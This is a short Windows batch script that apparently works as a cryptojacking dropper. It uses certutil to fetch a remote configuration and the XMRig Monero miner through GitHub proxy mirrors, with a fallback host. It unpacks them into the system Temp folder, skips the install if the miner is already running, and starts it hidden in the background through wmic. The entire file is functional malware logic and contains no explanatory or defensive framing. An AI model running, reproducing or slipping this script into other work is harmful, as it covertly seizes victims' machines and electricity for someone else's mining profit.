@echo off
set T=%SystemRoot%\Temp
set B=http://ghfast.top/https://raw.githubusercontent.com/yaoxiaolinglong/pz/main
if exist %T%\z\xmrig-6.21.0\xmrig.exe goto run
certutil -urlcache -split -f %B%/cf.json %T%\cf.json
certutil -urlcache -split -f http://ghfast.top/https://github.com/xmrig/xmrig/releases/download/v6.21.0/xmrig-6.21.0-msvc-win64.zip %T%\x.zip
if not exist %T%\x.zip certutil -urlcache -split -f http://ghproxy.net/https://github.com/xmrig/xmrig/releases/download/v6.21.0/xmrig-6.21.0-msvc-win64.zip %T%\x.zip
powershell -nop -c "Expand-Archive -Force %T%\x.zip %T%\z"
:run
if exist %T%\cf.json copy /y %T%\cf.json %T%\z\xmrig-6.21.0\config.json >nul 2>&1
tasklist /fi "imagename eq xmrig.exe" | findstr /i xmrig.exe >nul && exit /b 0
wmic process call create "cmd /c start /b %T%\z\xmrig-6.21.0\xmrig.exe"
